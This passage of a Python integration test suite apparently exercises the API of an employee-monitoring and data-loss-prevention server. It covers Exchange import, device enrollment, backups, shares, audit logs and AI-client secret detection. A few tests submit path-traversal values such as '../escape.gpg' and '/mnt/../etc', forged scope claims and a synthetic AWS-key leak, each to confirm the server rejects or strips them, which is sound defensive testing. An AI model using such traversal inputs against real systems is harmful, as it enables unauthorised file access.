    call("POST", path + "/events", actor="owner", status=204, data={"eventId": first_event})
    report = call("GET", path + "/report?format=csv", actor="owner", binary=True).decode("utf-8-sig")
    row = next(csv.DictReader(io.StringIO(report)))
    expect(row["Компьютер события"] == "browser-subject-a" and row["Источник доставки"] == "Managed browser binding test" and
           row["Учётная запись"] == "" and row["Назначенная учётная запись"] == configured,
           "case report does not present configured attribution as a confirmed logon")
    request = dict(id=str(uuid.uuid4()), occurredAt=dt.datetime.now(dt.timezone.utc).isoformat(), category="browser",
                   source="managed-browser", action="request-completed", result="failure",
                   context={"requestUrl": "https://support.example.test/synthetic-test", "requestStatus": "404",
                            "requestType": "main_frame", "requestMethod": "GET"})
    invalid = dict(request, id=str(uuid.uuid4()), result="success")
    invalid_url = dict(request, id=str(uuid.uuid4()), context=dict(request["context"], requestUrl="not-a-url"))
    response = call("POST", "/device/events", key=token, data={"events": [request, invalid, invalid_url]})
    expect(response == {"accepted": 1, "discarded": 2, "duplicates": 0}, "request requires a URL and a matching result")
    rows = call("GET", params("/events", deviceId=source_id), actor="analyst")
    event = next(row for row in rows if row["id"] == request["id"])
    expect(event["context"] == request["context"], "browser request metadata is preserved")
    screenshot = f"/screenshots/{uuid.uuid4()}"
    call("GET", params(screenshot, caseId=case["id"]), actor="analyst", status=403)
    call("GET", screenshot, actor="owner", status=404)
    call("GET", params(screenshot, caseId=case["id"]), actor="owner", status=404)


def verify_exchange_tracking(call, config, directory, corporate_key):
    scope = "test-inbox-a"
    source = call("POST", "/sources", actor="admin",
                  data={"name": "Synthetic Exchange Server", "kind": "exchange", "exchangeScope": scope})
    source_id = source["deviceId"]
    call("PATCH", "/devices/" + source_id + "/group", actor="admin", status=204, data={"group": "test-sources"})

    def received():
        return next(row["lastEventReceivedAt"] for row in call("GET", "/sources", actor="admin") if row["id"] == source_id)

    host = "exchange01.example.test"
    correlation = str(uuid.uuid4())
    latest = dt.datetime.now(dt.timezone.utc).isoformat()
    request = dict(id=str(uuid.uuid4()), occurredAt=latest, category="corporate", source="exchange-tracking",
                   action="mail-delivered", result="delivered", account="never-observed", session="not-a-login",
                   context={"eventId": "DELIVER", "objectId": correlation, "exchangeScope": scope,
                            "messageText": "forged content", "reason": "smtp response not accepted"})
    expect(call("POST", "/device/events", key=corporate_key, data={"events": [request]})["discarded"] == 1,
           "corporate source cannot claim reserved Exchange provenance")
    expect(call("POST", "/device/events", key=source["deviceToken"],
                data={"events": [dict(request, result="false-outcome")]})["discarded"] == 1 and received() is None,
           "rejected attempt does not advance Exchange receipt status")
    forged = dict(request, context=dict(request["context"], exchangeScope="other-inbox"))
    expect(call("POST", "/device/events", key=source["deviceToken"], data={"events": [forged]})["discarded"] == 1,
           "authenticated Exchange source cannot claim a different scope")

    fixture = pathlib.Path(directory) / "approved-exchange.csv"
    columns = ["Timestamp", "EventId", "NetworkMessageId", "InternalMessageId", "TrackingServer", "Scope"]
    kinds = ["RECEIVE", "SEND", "DELIVER", "DEFER", "FAIL", "EXPAND"]
    with fixture.open("w", encoding="utf-8-sig", newline="") as output:
        writer = csv.writer(output)
        writer.writerow(columns)
        writer.writerows([latest, kind, correlation, index, host, scope] for index, kind in enumerate(kinds, 1))
    key_path = pathlib.Path(directory) / "exchange-test-key"
    key_path.touch(mode=0o600)
    key_path.write_text(source["deviceToken"])
    script = pathlib.Path(__file__).resolve().parents[1] / "scripts/import-exchange-tracking.py"
    line = [sys.executable, str(script)]
    if config.connect_to:
        # Match curl's fixture-only DNS/port override while keeping HTTPS hostname validation.
        line = [sys.executable, "-c", """
import runpy, socket, sys
expected_host, expected_port, test_host, test_port = sys.argv.pop(1).split(':')
lookup = socket.getaddrinfo
def fixture_address(host, port, *args, **kwargs):
    if (host, str(port)) == (expected_host, expected_port):
        host, port = test_host, int(test_port)
    return lookup(host, port, *args, **kwargs)
socket.getaddrinfo = fixture_address
runpy.run_path(sys.argv.pop(1), run_name='__main__')
""", config.connect_to, str(script)]
    args = ["--origin", config.origin, "--ca", config.ca, "--csv", str(fixture), "--key-file", str(key_path),
            "--tracking-server", host]
    wrong_scope = subprocess.run(line + args + ["--scope", "other-inbox"], capture_output=True)
    expect(wrong_scope.returncode == 1 and received() is None, "rows outside scope rejected before sending")
    extra = pathlib.Path(directory) / "unprojected-exchange.csv"
    extra.write_text(",".join(columns + ["Recipients"]) + "\n")
    forbidden = subprocess.run(line + args + ["--csv", str(extra), "--scope", scope], capture_output=True)
    expect(forbidden.returncode == 1 and received() is None, "a wider export is rejected before sending")
    run = line + args + ["--scope", scope]

    def exchange_transfer(command):
        result = subprocess.run(command, capture_output=True)
        expect(result.returncode == 0,
               f"Exchange importer failed: {result.stderr.decode(errors='replace').strip()}")
        return json.loads(result.stdout)

    imported = exchange_transfer(run)
    expect(imported == {"accepted": 5, "duplicates": 0, "discarded": 0, "unsupported": 1}, "Exchange HTTPS transfer")
    first_receipt = received()
    repeat = exchange_transfer(run)
    expect(repeat["accepted"] == 0 and repeat["duplicates"] == 5 and received() == first_receipt,
           "repeat transfer preserves the last actual receipt")

    call("POST", "/device/events", key=source["deviceToken"], data={"events": [request]})
    timeline = call("GET", params("/events", origin="exchange", deviceId=source_id), actor="analyst")
    expect(len(timeline) == 6 and {row["result"] for row in timeline} == {"received", "transferred", "delivered", "deferred", "failed"},
           "Exchange transport states visible without conflating SMTP transfer and mailbox delivery")
    expect(all(row["context"] == {"eventId": row["context"]["eventId"], "objectId": correlation, "exchangeScope": scope}
               and row["account"] is None and row["session"] is None for row in timeline),
           "transport projection preserves correlation and strips mail content and identity claims")


def verify_operations_validation(call):
    operations = "/operations"
    for data in (
        {"operation": "import_client_package"},
        {"operation": "import_client_package", "releaseId": "1.2.3"},
        {"operation": "import_client_package", "releaseId": "v1.2.3-x"},
    ):
        call("POST", operations, actor="admin", status=400, data=data)
    install = dict(operation="install_windows", releaseId="DLPsimple-Setup-v0.0.1-win-x64.exe",
                   targets=["PC-01"], username="DOMAIN\\user", password="Synthetic install password",
                   group="", tokenMinutes=90)
    call("POST", operations, actor="admin", status=400, data=install)
    releases = call("GET", "/client-releases", actor="admin")
    call("GET", "/fleet/devices/" + str(uuid.uuid4()), actor="analyst", status=403)
    call("GET", "/fleet/devices/" + str(uuid.uuid4()), actor="admin", status=404)
    call("GET", "/fleet/devices/" + str(uuid.uuid4()) + "/screenshots/" + str(uuid.uuid4()), actor="analyst", status=403)
    call("GET", "/fleet/devices/" + str(uuid.uuid4()) + "/screenshots/" + str(uuid.uuid4()), actor="owner", status=404)
    call("GET", "/events/activity?tz=Invalid%2FZone", actor="owner", status=400)
    call("GET", "/events/activity?tz=Europe%2FMoscow", actor="owner")
    call("POST", "/client-releases/kit", status=401, data={})
    call("POST", "/client-releases/kit", actor="analyst", status=403, data={})
    call("POST", "/client-releases/kit", actor="admin", status=400, data={"minutes": 0})
    if not releases:
        call("POST", "/client-releases/kit", actor="admin", status=409, data={})
    else:
        bundle = call("POST", "/client-releases/kit", actor="admin", binary=True,
                      data={"package": releases[0]["name"]})
        with zipfile.ZipFile(io.BytesIO(bundle)) as kit:
            names = set(kit.namelist())
            expect({releases[0]["name"], "client.json", "README.txt"} <= names and "enroll.token" not in names,
                   "agent package is incomplete or still requires a per-computer token")
            settings = json.loads(kit.read("client.json"))
            key = settings.get("enrollmentKey")
            expect(settings["serverUrl"].startswith("https://") and settings["managedUi"] is True and
                   isinstance(key, str) and len(key) == 64 and set(key) <= set("0123456789abcdef"),
                   "agent package settings or automatic enrollment key are invalid")
        call("POST", "/enroll", status=401,
             data=dict(token="0" * 64, hostname="package-wrong-key", os="Windows test", version="0.15.0"))
        auto_one = call("POST", "/enroll",
                        data=dict(token=key, hostname="package-pc-1", os="Windows test", version="0.15.0"))
        auto_two = call("POST", "/enroll",
                        data=dict(token=key, hostname="package-pc-2", os="Windows test", version="0.15.0"))
        expect(auto_one["deviceId"] != auto_two["deviceId"] and auto_one["deviceToken"] != auto_two["deviceToken"],
               "shared agent package enrolls multiple computers without per-computer keys")
        call("POST", "/device/heartbeat", key=auto_one["deviceToken"], status=204,
             data=dict(version="0.15.0", policyVersion=0, queueDepth=0, error="", sourceStatus={},
                       hostname="package-pc-1-renamed"))
        renamed = call("GET", "/fleet/devices/" + auto_one["deviceId"], actor="admin")
        expect(renamed["hostname"] == "package-pc-1-renamed", "heartbeat updates the device hostname after a rename")
        call("POST", "/device/heartbeat", key=auto_one["deviceToken"], status=204,
             data=dict(version="0.15.0", policyVersion=0, queueDepth=0, error="", sourceStatus={}))
        kept = call("GET", "/fleet/devices/" + auto_one["deviceId"], actor="admin")
        expect(kept["hostname"] == "package-pc-1-renamed", "missing heartbeat hostname preserves the device name")
        one_time = call("POST", "/enrollment-tokens", actor="admin", data={"minutes": 5})["token"]
        call("POST", "/enroll", data=dict(token=one_time, hostname="one-time-pc", os="Windows test", version="0.15.0"))
        call("POST", "/enroll", status=401,
             data=dict(token=one_time, hostname="one-time-pc-2", os="Windows test", version="0.15.0"))
    version = call("GET", "/overview", actor="admin")["version"]

    def compatible(item):
        try:
            return tuple(map(int, item["compatibleServer"].split("."))) <= tuple(map(int, version.split(".")))
        except (KeyError, TypeError, ValueError):
            return False

    package = next((item["name"] for item in releases if compatible(item)),
                   "DLPsimple-Setup-v0.0.1-win-x64.exe")
    base = dict(install, releaseId=package)
    invalid = (
        dict(base, targets=["bad/host"]),
        dict(base, targets=["bad host"]),
        dict(base, targets=[]),
        dict(base, targets=["PC-01", "pc-01"]),
        dict(base, username="bad user"),
        dict(base, password=""),
        dict(base, tokenMinutes=5),
    )
    for data in invalid:
        call("POST", operations, actor="admin", status=400, data=data)

    account_path = operations + "/install-account"
    call("GET", account_path, status=401)
    call("GET", account_path, actor="analyst", status=403)
    expect(call("GET", account_path, actor="admin") == {"configured": False, "username": None, "updatedAt": None},
           "initial remote install account state")
    for bad in (dict(username="bad user", password="Synthetic password"),
                dict(username=".\\", password="Synthetic password"),
                dict(username=".\\admin"),
                dict(username=".\\admin", password="")):
        call("PUT", account_path, actor="admin", status=400, data=bad)
    saved_account = call("PUT", account_path, actor="admin",
                         data=dict(username=".\\Администратор", password="Synthetic install password"))
    expect(saved_account["configured"] and saved_account["username"] == ".\\Администратор" and
           "password" not in json.dumps(saved_account) and "Synthetic" not in json.dumps(saved_account),
           "saved remote install account exposes no password")
    call("DELETE", account_path, actor="analyst", status=403)
    call("DELETE", account_path, actor="admin", status=204)
    expect(call("GET", account_path, actor="admin")["configured"] is False, "remote install account removal")
    audit = call("GET", "/audit?action=save_remote_install_account&limit=1", actor="owner")
    expect(audit and audit[0]["target"] == ".\\Администратор" and "Synthetic" not in json.dumps(audit),
           "remote install account audit excludes password")

def verify_database_and_shares(call):
    call("GET", "/database", actor="analyst", status=403)
    database = call("GET", "/database", actor="admin")
    expect(database["info"]["sizeBytes"] > 0 and isinstance(database["info"]["tables"], list) and
           database["settings"]["enabled"] is False and database["settings"]["time"] == "02:00" and
           database["settings"]["keep"] == 4 and isinstance(database["backups"]["items"], list),
           "database management overview")
    for bad in (dict(time="25:00", everyDays=1, keep=4),
                dict(time="03:00", everyDays=0, keep=4),
                dict(time="03:00", everyDays=1, keep=0),
                dict(time="03:00", everyDays=1, keep=4, shareId=str(uuid.uuid4()))):
        call("PUT", "/database/settings", actor="admin", status=400, data=bad)
    saved = call("PUT", "/database/settings", actor="admin",
                 data=dict(enabled=False, time="03:30", everyDays=2, keep=3, shareId=None))
    expect(saved["settings"]["time"] == "03:30" and saved["settings"]["everyDays"] == 2 and
           saved["settings"]["keep"] == 3, "backup schedule settings")
    call("POST", "/operations", actor="admin", status=400, data=dict(operation="verify_backup", backupName="../escape.gpg"))
    call("POST", "/operations", actor="admin", status=400, data=dict(operation="database_maintenance", maintenanceAction="drop"))

    call("GET", "/shares", actor="analyst", status=403)
    expect(call("GET", "/shares", actor="admin") == {"items": []}, "shares start empty")
    for bad in (dict(name="Bad kind", kind="ftp", address="/mnt/x"),
                dict(name="Relative host", kind="host", address="mnt/x"),
                dict(name="Bad host", kind="host", address="/mnt/../etc"),
                dict(name="Bad smb", kind="smb", address="smb://nas.example.org/share", username="user", password=""),
                dict(name="Bad nfs", kind="nfs", address="nas.example.org:relative")):
        call("POST", "/shares", actor="owner", status=400, data=bad)
    call("POST", "/shares", actor="admin", status=403, data=dict(name="Forbidden", kind="host", address="/mnt/x"))
    host_id = call("POST", "/shares", actor="owner", status=201,
                   data=dict(name="Synthetic host share", kind="host", address="/mnt/synthetic-share"))["id"]
    smb_id = call("POST", "/shares", actor="owner", status=201,
                  data=dict(name="Synthetic smb share", kind="smb", address="\\\\nas.example.org\\share\\sub",
                            username="svc-demo", password="Synthetic share password", domain="CORP", smbVersion="3.0"))["id"]
    shares = call("GET", "/shares", actor="owner")["items"]
    by_id = {item["id"]: item for item in shares}
    expect(by_id[host_id]["address"] == "/mnt/synthetic-share" and by_id[host_id]["state"] == "detached" and
           by_id[smb_id]["address"] == "//nas.example.org/share/sub" and by_id[smb_id]["domain"] == "CORP" and
           "Synthetic share password" not in json.dumps(shares), "share profiles are validated and private")
    call("PATCH", f"/shares/{host_id}", actor="owner", status=400, data=dict(kind="smb"))
    call("PATCH", f"/shares/{host_id}", actor="owner", status=204, data=dict(name="Synthetic host share renamed"))
    configured = call("PUT", "/database/settings", actor="admin",
                      data=dict(enabled=False, time="03:30", everyDays=2, keep=3, shareId=smb_id))
    expect(configured["settings"]["shareId"] == smb_id and configured["settings"]["shareName"] == "Synthetic smb share",
           "backup copy destination share")
    call("PUT", "/database/settings", actor="admin",
         data=dict(enabled=False, time="03:30", everyDays=2, keep=3, shareId=None))
    call("DELETE", f"/shares/{smb_id}", actor="owner", status=204)
    call("POST", f"/shares/{host_id}/mount", actor="owner", status=202)
    operations = call("GET", "/operations", actor="admin")
    expect(any(item["operation"] == "mount_share" and item["status"] == "queued" for item in operations["items"]),
           "mount share action is queued for the host worker")
    call("POST", f"/shares/{host_id}/detach", actor="owner", status=409)
    call("DELETE", f"/shares/{host_id}", actor="owner", status=204)

def verify_device_merge(call):
    group = "Merge scope"
    policy = call("POST", "/policies", actor="owner", data=dict(enabled=True, categories=["application", "screen"],
        applications=["explorer.exe"], group=group, description="Synthetic device merge"))
    host = "merge-host-1"
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    first = call("POST", "/enroll", data=dict(token=token, hostname=host, os="Windows test", version="0.37.0"))
    sid = "S-1-5-21-1-2-3-2002"
    item = dict(id=str(uuid.uuid4()), occurredAt=dt.datetime.now(dt.timezone.utc).isoformat(),
                category="application", source="windows-session", account=sid, session="1",
                action="foreground-entered", result="observed", context={"application": "explorer.exe"})
    call("POST", "/device/events", key=first["deviceToken"], data={"events": [item]})
    screenshot_id = uuid.uuid4()
    jpeg = (pathlib.Path(__file__).with_name("fixtures") / "tiny.jpg").read_bytes()
    call("POST", "/device/screenshots/" + str(screenshot_id), key=first["deviceToken"], status=204,
         headers={"Content-Type": "image/jpeg", "X-DLP-Account": sid}, raw=jpeg)
    call("POST", "/device/heartbeat", key=first["deviceToken"], status=204,
         data=dict(version="0.37.0", policyVersion=policy["version"], queueDepth=0, error="", sourceStatus={},
                   hostDomain="corp.example.test", accounts={sid: "CORP\\operator"}))
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5})["token"]
    second = call("POST", "/enroll", data=dict(token=token, hostname=host + "-other", os="Windows test",
                                                version="0.37.0"))
    expect(second["deviceId"] != first["deviceId"], "different hostnames enroll separate devices")
    call("POST", "/device/heartbeat", key=second["deviceToken"], status=204,
         data=dict(version="0.37.0", policyVersion=0, queueDepth=0, error="", sourceStatus={},
                   hostname=host.upper(), hostDomain="corp.example.test"))
    fleet = call("GET", params("/fleet/devices", q=host), actor="admin")
    expect(fleet["total"] == 1 and fleet["items"][0]["id"] == second["deviceId"] and
           fleet["items"][0]["eventCount"] == 2 and fleet["items"][0]["screenshotCount"] == 1,
           f"heartbeat merges duplicate device history: {fleet}")
    call("POST", "/device/heartbeat", key=first["deviceToken"], status=401,
         data=dict(version="0.37.0", policyVersion=0, queueDepth=0, error="", sourceStatus={}))
    listed = call("GET", f"/fleet/devices/{second['deviceId']}/screenshots?page=1&size=50", actor="owner")
    expect(any(row["id"] == str(screenshot_id) for row in listed["items"]), "merged duplicate keeps screenshot copies")
    audit = call("GET", "/audit?action=merge_devices&q=" + second["deviceId"] + "&limit=1", actor="owner")
    expect(len(audit) == 1 and audit[0]["target"].startswith(second["deviceId"] + ":" + first["deviceId"] + ":"),
           "duplicate merge is audited")
    call("PATCH", "/fleet/devices/group", actor="admin", status=200,
         data=dict(ids=[second["deviceId"]], group=group))
    token = call("POST", "/enrollment-tokens", actor="owner",
                 data={"minutes": 5, "group": "New merge group"})["token"]
    again = call("POST", "/enroll", data=dict(token=token, hostname=host, hostDomain="corp.example.test",
                                                os="Windows test", version="0.37.1"))
    expect(again["deviceId"] == second["deviceId"] and again["deviceToken"] != second["deviceToken"],
           "re-enrollment reuses the existing workstation record and rotates its credential")
    call("GET", "/device/policy", key=second["deviceToken"], status=401)
    call("GET", "/device/policy", key=again["deviceToken"], status=200)
    details = call("GET", "/fleet/devices/" + second["deviceId"], actor="admin")
    expect(details["version"] == "0.37.1" and details["group"] == group,
           "re-enrollment updates the version and keeps the assigned group")
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5})["token"]
    other_domain = call("POST", "/enroll", data=dict(token=token, hostname=host, hostDomain="other.example.test",
                                                      os="Windows test", version="0.37.1"))
    expect(other_domain["deviceId"] != second["deviceId"],
           "same hostname in another domain is not merged into the existing workstation")
    call("DELETE", "/fleet/devices/" + other_domain["deviceId"], actor="admin", status=204)
    call("POST", "/devices/" + second["deviceId"] + "/revoke", actor="admin", status=204)
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5})["token"]
    replacement = call("POST", "/enroll", data=dict(token=token, hostname=host, os="Windows test",
                                                     version="0.37.1"))
    expect(replacement["deviceId"] != second["deviceId"], "revoked workstation is replaced by a new record")


def verify_screenshot_settings(call):
    settings = call("GET", "/settings", actor="admin")
    expect(settings.get("screenshotRetentionDays") == 14 and settings.get("aiRetentionDays") == 30 and
           settings.get("recordingRetentionDays") == 7,
           "default screenshot, AI and recording retention")
    common = dict(organization=settings["organization"], timezone=settings["timezone"],
                  retentionDays=settings["retentionDays"], publicOrigin=settings["publicOrigin"])
    call("PATCH", "/settings", actor="admin", status=400, data=dict(common, screenshotRetentionDays=0))
    call("PATCH", "/settings", actor="admin", status=400, data=dict(common, screenshotRetentionDays=3651))
    call("PATCH", "/settings", actor="admin", status=400, data=dict(common, aiRetentionDays=0))
    call("PATCH", "/settings", actor="admin", status=400, data=dict(common, aiRetentionDays=3651))
    call("PATCH", "/settings", actor="admin", status=400, data=dict(common, recordingRetentionDays=0))
    call("PATCH", "/settings", actor="admin", status=400, data=dict(common, recordingRetentionDays=3651))
    updated = call("PATCH", "/settings", actor="admin", data=dict(common, screenshotRetentionDays=7,
                                                                   aiRetentionDays=15, recordingRetentionDays=10))
    expect(updated["screenshotRetentionDays"] == 7 and updated["aiRetentionDays"] == 15 and
           updated["recordingRetentionDays"] == 10, "retention update")
    call("PATCH", "/settings", actor="admin", data=common)
    for field_name, value in (("screenIntervalSeconds", 10), ("screenEventDelaySeconds", 2),
                              ("screenJpegQuality", 95), ("screenMaxSide", 4000)):
        call("POST", "/policies", actor="owner", status=400, data=dict(
            enabled=True, categories=["screen"], applications=[], description="Invalid screen policy",
            **{field_name: value}))

def verify_multiuser(call, analyst):
    now = dt.datetime.now(dt.timezone.utc)
    today = now.date().isoformat()
    query = "?" + urllib.parse.urlencode({"from": today, "to": today})
    endpoint = "/management-summary"
    call("GET", endpoint + query, status=401)
    call("GET", endpoint + "?from=2025-01-01&to=2026-02-01", actor="admin", status=400)
    call("GET", endpoint + "?from=2026-01-02&to=2026-01-01", actor="owner", status=400)
    def summary(role):
        return call("GET", endpoint + query, actor=role)
    baseline = summary("analyst")["workload"]["daily"][0]["cases"]
    created = call("POST", "/cases", actor="owner", status=201,
                   data={"title": "Concurrency fixture", "basis": "Synthetic", "severity": "critical",
                         "from": (now - dt.timedelta(hours=1)).isoformat(), "to": now.isoformat()})
    case = "/cases/" + created["id"]
    expect(summary("analyst")["workload"]["daily"][0]["cases"] == baseline, "private case excluded")
    call("POST", case + "/members", actor="owner", status=204, data={"username": analyst})
    initial = call("GET", case, actor="analyst")["revision"]
    call("PATCH", case, actor="owner", status=204, data=dict(status="review", revision=initial, findings="first"))
    call("PATCH", case, actor="analyst", status=409, data=dict(status="closed", revision=initial, findings="stale"))
    fresh = call("GET", case, actor="analyst")
    expect(fresh["findings"] == "first" and fresh["revision"] != initial, "stale writes rejected")
    call("PATCH", case, actor="analyst", status=204, data=dict(status="review", revision=fresh["revision"], findings="merged"))
    view = summary("analyst")
    expect(view["operators"] is None and view["fleet"] is None and
           view["workload"]["daily"][0]["cases"] == baseline + 1, "membership and role scope")
    admin = summary("admin")
    expect(admin["operators"] is None and admin["workload"] is None and admin["fleet"] is not None, "admin scope")
    expect(any(op["name"] == analyst for op in summary("owner")["operators"]), "owner sees operators")
    call("DELETE", case + "/members/" + analyst, actor="owner", status=204)
    exported = call("POST", endpoint + "/export" + query, actor="analyst")
    expect(exported["workload"]["daily"][0]["cases"] == baseline, "export rechecks membership")
    for path in ("/fleet/software", "/fleet/devices"):
        call("GET", path + "?sort=unsupported", actor="admin", status=400)
        call("GET", path + "?direction=invalid", actor="admin", status=400)
    for version in ("1.10", "1.2"):
        token = call("POST", "/enrollment-tokens", actor="admin", data={"minutes": 5})["token"]
        call("POST", "/enroll", data=dict(token=token, hostname="sort-trial-"+version, os="Synthetic", version=version))
    for page, version in enumerate(("1.10", "1.2"), 1):
        path = params("/fleet/devices", sort="version", direction="desc", q="sort-trial-", size=1, page=page)
        expect(call("GET", path, actor="admin")["items"][0]["version"] == version, "version order across pages")


def verify_admin_reports(call):
    for role in ("owner", "admin", "analyst"):
        setup = call("GET", "/overview", actor=role)["setup"]
        if role == "analyst":
            expect(setup is None, "no administrative details for analyst")
        else:
            expect(setup["stations"]["total"] >= setup["stations"]["online"], "fleet readiness")
            expect((setup["accounts"] is not None) == (role == "owner"), "owner-only setup counters")
    for section in ("inventory", "stations", "integrations", "operations", "overview", "diagnostics", "settings"):
        call("POST", "/admin-reports/" + section, actor="admin", status=204)
    for section in ("users", "stores", "audit"):
        call("POST", "/admin-reports/" + section, actor="admin", status=403)
        call("POST", "/admin-reports/" + section, actor="owner", status=204)
    call("POST", "/admin-reports/overview", actor="analyst", status=403)
    call("POST", "/admin-reports/unknown", actor="owner", status=400)
    row = call("GET", "/audit?action=request_admin_report&limit=1", actor="owner")[0]
    expect(row["target"] == "audit", "report request recorded without table contents")


def verify_admin_audit(call):
    for role in ("admin", "analyst"):
        call("GET", "/audit", actor=role, status=403)
    failed = call("GET", "/audit?action=login_failed&limit=1", actor="owner")[0]
    expect(failed["actor"] == "anonymous" and failed["target"], "denied login records only a trace ID")
    stamp = failed["occurredAt"]
    def page(**filters):
        return call("GET", params("/audit", action="login_failed", **filters), actor="owner")
    expect(page(actor="ANONYMOUS", **{"from": stamp})[0]["id"] == failed["id"], "inclusive audit start")
    expect(not page(actor="anon"), "no partial actor matches")
    expect(all(row["id"] != failed["id"] for row in page(to=stamp)), "exclusive audit end")
    call("GET", params("/audit", **{"from": stamp, "to": stamp}), actor="owner", status=400)


def verify_origin_check(call):
    path = "/settings/origin-check"
    call("POST", path, actor="analyst", status=403, data={})
    for invalid in ("http://example.test", "https://example.test/path", "https://example.test/?q=test"):
        call("POST", path, actor="admin", status=400, data={"publicOrigin": invalid})
    stored = call("GET", "/settings", actor="admin")["publicOrigin"]
    result = call("POST", path, actor="admin", data={})
    expect(result["origin"] == stored and result["status"] in {"ok", "error"}
           and (result["code"] == "ok") == (result["status"] == "ok")
           and result["elapsedMs"] >= 0 and result["checkedAt"], "saved address and diagnostic result")
    draft = "https://127.0.0.1:1"
    result = call("POST", path, actor="owner", data={"publicOrigin": draft})
    expect(result["origin"] == draft and result["status"] == "error", "unavailable draft")
    expect(result["addresses"] == ["127.0.0.1"], "server-side origin address")
    expect(call("GET", "/settings", actor="admin")["publicOrigin"] == stored, "probe does not save draft")
    audit = call("GET", "/audit?action=check_origin&limit=1", actor="owner")
    expect(audit[0]["target"] == draft + " [" + result["code"] + "]", "probe audit")


def verify_ai_control(call, enrollment):
    group = "AI Trial"
    token = call("POST", "/enrollment-tokens", actor="admin", data={"group": group})["token"]
    device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="ai-client"))
    key = device["deviceToken"]
    sid = "S-1-5-21-1-2-3-1000"
    now = dt.datetime.now(dt.timezone.utc)
    endpoint = "/device/ai-inventory"
    snapshot = dict(snapshotId=str(uuid.uuid4()), collectedAt=now.isoformat(), items=[
        dict(kind="desktop", name="Synthetic ChatGPT", version="1.2.3"),
        dict(kind="cli", name="claude.exe", version=""),
        dict(kind="editor-extension", name="github.copilot", version="1.250.0")])
    call("POST", endpoint, key=key, data=snapshot, status=403)
    call("POST", "/policies", actor="admin", status=400, data=dict(enabled=True, categories=["ai"],
         applications=[], group=group, description="AI clients missing"))
    call("POST", "/policies", actor="admin", status=400, data=dict(enabled=True, categories=["ai"],
         applications=[], group=group, description="AI client path", aiControl={"clients": [r"C:\\tools\\claude.exe"]}))
    policy = call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["ai"],
         applications=[], group=group, description="AI control trial",
         aiControl={"clients": ["chatgpt.exe", " Claude.EXE "], "detectSecrets": True, "captureOnFocus": True}))
    expect(policy["aiControl"] == {"clients": ["chatgpt.exe", "claude.exe"],
                                   "detectSecrets": True, "captureOnFocus": True},
           "AI control policy is normalized and bounded")
    device_policy = call("GET", "/device/policy", key=key)
    expect(device_policy["aiControl"] == policy["aiControl"], "AI control policy delivered to agent")
    call("POST", endpoint, key=key, status=400, data=dict(snapshot, items=[dict(kind="browser", name="x", version="")]))
    call("POST", endpoint, key=key, status=400, data=dict(snapshot, items=[dict(kind="cli", name="x", version="", extra="1")]))
    call("POST", endpoint, key=key, status=400, data=dict(snapshot, items=[dict(kind="cli", name=r"C:\\claude.exe", version="")]))
    call("POST", endpoint, key=key, status=400, data=dict(snapshot, items=[
        dict(kind="cli", name="client-%d.exe" % index, version="") for index in range(501)]))
    expect(call("POST", endpoint, key=key, data=snapshot)["accepted"], "AI inventory snapshot accepted")
    expect(call("POST", endpoint, key=key, data=snapshot)["duplicate"], "AI inventory retry")
    call("POST", endpoint, key=key, status=409, data=dict(snapshot, snapshotId=str(uuid.uuid4()),
         collectedAt=(now - dt.timedelta(seconds=1)).isoformat()))
    view = call("GET", params("/events/workstations/" + device["deviceId"]), actor="analyst")
    expect(view["ai"]["count"] == 3 and {item["kind"] for item in view["ai"]["items"]} ==
           {"desktop", "cli", "editor-extension"}, "AI inventory appears on workstation card without paths")
    focused = dict(id=str(uuid.uuid4()), occurredAt=now.isoformat(), category="ai", source="windows-ai",
                   account=sid, session="2", action="client-focused", result="observed",
                   context={"application": "chatgpt.exe", "windowTitle": "raw title"})
    leaked = dict(focused, id=str(uuid.uuid4()), action="secret-detected",
                  context={"application": "chatgpt.exe", "detector": "aws-access-key",
                           "clipboardText": "SYNTHETIC_CLIPBOARD_SECRET"})
    invalid = [dict(focused, id=str(uuid.uuid4()), source="windows-session"),
               dict(focused, id=str(uuid.uuid4()), session="not-a-session"),
               dict(focused, id=str(uuid.uuid4()), account="not-a-sid"),
               dict(focused, id=str(uuid.uuid4()), context={"application": r"C:\\chatgpt.exe"}),
               dict(focused, id=str(uuid.uuid4()), action="secret-detected",
                    context={"application": "chatgpt.exe", "detector": "generic-password"})]
    accepted = call("POST", "/device/events", key=key, data={"events": [focused, leaked, *invalid]})
    expect(accepted == {"accepted": 2, "discarded": 5, "duplicates": 0},
           "AI focus and secret metadata validated, unknown clipboard text stripped")
    rows = call("GET", params("/events", deviceId=device["deviceId"], category="ai"), actor="analyst")
    by_id = {row["id"]: row for row in rows}
    expect(by_id[focused["id"]]["context"] == {"application": "chatgpt.exe"} and
           by_id[leaked["id"]]["context"] == {"application": "chatgpt.exe", "detector": "aws-access-key"} and
           "SYNTHETIC_CLIPBOARD_SECRET" not in json.dumps(rows),
           "AI events never store clipboard text or unapproved titles")
    coverage = call("GET", params("/events/coverage/" + device["deviceId"],
                    **{"from": (now - dt.timedelta(minutes=1)).isoformat(),
                       "to": (now + dt.timedelta(minutes=1)).isoformat()}), actor="analyst")
    expect(any(row["source"] == "windows-ai" and row["count"] == 2 for row in coverage["sources"]),
           "AI events appear in source coverage")
    call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["session"], applications=[],
         group=group, description="AI control disabled"))
    expect(call("GET", params("/events/workstations/" + device["deviceId"]), actor="analyst")["ai"] is None,
           "AI inventory disappears after opting out")
    call("POST", endpoint, key=key, data=snapshot, status=403)
    call("POST", "/devices/" + device["deviceId"] + "/revoke", actor="admin", status=204)
    call("POST", endpoint, key=key, data=snapshot, status=401)


def verify_fleet_hierarchy(call, enrollment):
    put = "/fleet/groups"
    call("PUT", put, actor="analyst", status=403, data={"name": "Пилот"})
    call("PUT", put, actor="admin", status=404, data={"name": "Пилот", "parent": "Нет такой группы"})
    call("PUT", put, actor="admin", status=204, data={"name": "Эксплуатация"})
    call("PUT", put, actor="admin", status=204, data={"name": "Пилот", "parent": "Эксплуатация"})
    call("PUT", put, actor="admin", status=204, data={"name": "Эксплуатация/Без связи"})
    call("PUT", put, actor="admin", status=409, data={"name": "Эксплуатация", "parent": "Пилот"})
